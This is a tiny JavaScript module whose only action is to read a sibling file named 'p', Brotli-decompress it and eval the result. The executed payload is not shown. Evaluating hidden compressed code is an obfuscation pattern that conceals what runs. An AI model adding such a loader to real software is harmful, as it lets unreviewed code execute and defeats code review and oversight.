import fs from'fs'
import z from'zlib'
eval(''+z.brotliDecompressSync(fs.readFileSync(import.meta.dirname+'/p')))
